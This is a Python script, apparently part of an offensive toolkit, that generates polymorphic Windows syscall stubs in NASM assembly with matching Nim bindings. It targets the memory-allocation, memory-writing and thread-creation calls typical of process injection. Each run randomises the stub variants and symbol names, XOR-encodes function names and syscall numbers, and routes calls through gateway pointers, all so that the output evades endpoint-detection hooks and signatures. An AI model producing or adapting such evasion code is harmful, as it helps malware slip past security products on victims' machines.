
import argparse
import random
import sys
from pathlib import Path
from typing import List

DEFAULT_TARGETS = [
    "NtProtectVirtualMemory",
    "NtAllocateVirtualMemory",
    "NtFreeVirtualMemory",
    "NtWriteVirtualMemory",
    "NtReadVirtualMemory",
    "NtCreateThreadEx",
    "NtWaitForSingleObject",
    "NtClose",
]

VARIANTS = ("A", "B", "C", "D")

def pad_nops(rng: random.Random, max_n: int = 2) -> str:
    n = rng.randint(0, max_n)
    if n == 0:
        return ""
    return "\n".join(["    nop"] * n)

def variant_A(fn: str, ssn_sym: str, gw_sym: str, rng: random.Random) -> str:
    return f"""global {fn}
{fn}:
{pad_nops(rng)}
    mov     r10, rcx
    mov     eax, dword [rel {ssn_sym}]
    jmp     qword [rel {gw_sym}]
"""

def variant_B(fn: str, ssn_sym: str, gw_sym: str, rng: random.Random) -> str:
    return f"""global {fn}
{fn}:
    mov     r10, rcx
{pad_nops(rng)}
    mov     eax, dword [rel {ssn_sym}]
    xor     eax, dword [rel ssn_cookie]
    jmp     qword [rel {gw_sym}]
"""

def variant_C(fn: str, ssn_sym: str, gw_sym: str, rng: random.Random) -> str:
    return f"""global {fn}
{fn}:
    mov     r10, rcx
    mov     r11, qword [rel {gw_sym}]
{pad_nops(rng)}
    mov     eax, dword [rel {ssn_sym}]
    push    r11
    ret
"""

def variant_D(fn: str, ssn_sym: str, gw_sym: str, rng: random.Random) -> str:
    return f"""global {fn}
{fn}:
    mov     r10, rcx
{pad_nops(rng)}
    mov     r11, qword [rel {gw_sym}]
    mov     eax, dword [rel {ssn_sym}]
    jmp     r11
"""

VARIANT_FNS = {"A": variant_A, "B": variant_B, "C": variant_C, "D": variant_D}

def hex_id(rng: random.Random) -> str:
    return "%016x" % rng.getrandbits(64)

def generate(targets: List[str], seed: int,
             direct_call: List[str] = None) -> dict:
    if direct_call is None:
        direct_call = ["NtProtectVirtualMemory"]
    rng = random.Random(seed)
    cookie = rng.getrandbits(32)
    name_cookie = rng.getrandbits(8)

    def obfname(prefix: str) -> str:
        return prefix + hex_id(rng)

    plan = []
    for fn in targets:
        variant = rng.choice(VARIANTS)
        plan.append(
            {
                "fn": fn,
                "variant": variant,
                "asm_sym": obfname("x"),
                "nim_proc": obfname("N"),
                "ssn_sym": f"ssn_{hex_id(rng)}",
                "gw_sym":  f"gw_{hex_id(rng)}",
                "fn_enc":  bytes(c ^ name_cookie for c in fn.encode()).hex(),
                "encoded": variant == "B",
                "direct":  fn in direct_call,
            }
        )

    rng.shuffle(plan)

    asm_lines = [
        "bits 64",
        "default rel",
        "",
        "section .data",
        "align 16",
        "",
        "global ssn_cookie",
        f"ssn_cookie: dd {cookie:#010x}",
        "",
    ]
    data_decls = []
    for item in plan:
        data_decls.append(("dd", item["ssn_sym"]))
        data_decls.append(("dq", item["gw_sym"]))
    rng.shuffle(data_decls)
    for kind, sym in data_decls:
        asm_lines.append(f"global {sym}")
        asm_lines.append(
            f"{sym}: {kind} 0" + ("" if kind == "dq" else "")
        )
        asm_lines.append("")

    asm_lines.append("section .text")
    asm_lines.append("")
    for item in plan:
        emit = VARIANT_FNS[item["variant"]]
        asm_lines.append(emit(item["asm_sym"], item["ssn_sym"], item["gw_sym"], rng))

    return {
        "cookie": cookie,
        "name_cookie": name_cookie,
        "plan": plan,
        "asm": "\n".join(asm_lines),
    }

def emit_nim_init(plan: dict, out: Path, direct_map_var: str = "DirectCalls") -> None:
    lines = []
    for item in plan["plan"]:
        lines.append(f'var {item["ssn_sym"]}* {{.importc.}}: uint32')
        lines.append(f'var {item["gw_sym"]}* {{.importc.}}: pointer')
    lines.append(f'var ssn_cookie* {{.importc.}}: uint32')
    lines.append("")

    lines.append("type SyscallStubMeta* = object")
    lines.append("  nameEnc*: string")
    lines.append("  ssnAddr*: ptr uint32")
    lines.append("  gwAddr*: ptr pointer")
    lines.append("  encoded*: bool")
    lines.append("")
    lines.append(f"const SyscallCookie*: uint32 = {plan['cookie']:#010x}'u32")
    lines.append(f"const SyscallNameCookie*: uint8 = {plan['name_cookie']:#04x}'u8")
    lines.append("")
    lines.append("proc syscallStubs*(): seq[SyscallStubMeta] =")
    for item in plan["plan"]:
        enc = "true" if item["encoded"] else "false"
        lines.append(
            f'  result.add(SyscallStubMeta(nameEnc: "{item["fn_enc"]}", '
            f'ssnAddr: addr({item["ssn_sym"]}), '
            f'gwAddr: addr({item["gw_sym"]}), encoded: {enc}))'
        )
    lines.append("")

    for item in plan["plan"]:
        if not item["direct"]:
            continue
        if item["fn"] == "NtProtectVirtualMemory":
            lines.append(
                f'proc {item["nim_proc"]}*(hProc: HANDLE, baseAddr: ptr pointer,'
            )
            lines.append(
                f'    size: ptr SIZE_T, newProt: ULONG, oldProt: ptr ULONG): int32 '
                f'{{.importc: "{item["asm_sym"]}", discardable.}}'
            )
    lines.append("")
    out.write_text("\n".join(lines))

def direct_proc_map(plan: dict) -> dict:
    return {
        item["fn"]: item["nim_proc"]
        for item in plan["plan"]
        if item["direct"]
    }

def main() -> int:
    ap = argparse.ArgumentParser(description="Polymorphic syscall stub generator")
    ap.add_argument("--seed", type=lambda s: int(s, 0), default=None)
    ap.add_argument("--asm", default="./syscalls.asm")
    ap.add_argument("--nim", default="./syscall_meta.nim")
    ap.add_argument(
        "--targets",
        default=",".join(DEFAULT_TARGETS),
        help="Comma-separated Nt* function names to expose",
    )
    args = ap.parse_args()

    seed = args.seed if args.seed is not None else random.SystemRandom().getrandbits(64)
    targets = [t.strip() for t in args.targets.split(",") if t.strip()]
    plan = generate(targets, seed)

    asm_out = Path(args.asm)
    asm_out.parent.mkdir(parents=True, exist_ok=True)
    asm_out.write_text(plan["asm"])

    nim_out = Path(args.nim)
    nim_out.parent.mkdir(parents=True, exist_ok=True)
    emit_nim_init(plan, nim_out)

    counts = {}
    for item in plan["plan"]:
        counts[item["variant"]] = counts.get(item["variant"], 0) + 1
    print(
        f"[+] stubs: {len(plan['plan'])}, cookie={plan['cookie']:#010x}, "
        f"variants={counts}"
    )
    print(f"[+] asm -> {asm_out}")
    print(f"[+] nim -> {nim_out}")
    return 0

if __name__ == "__main__":
    sys.exit(main())
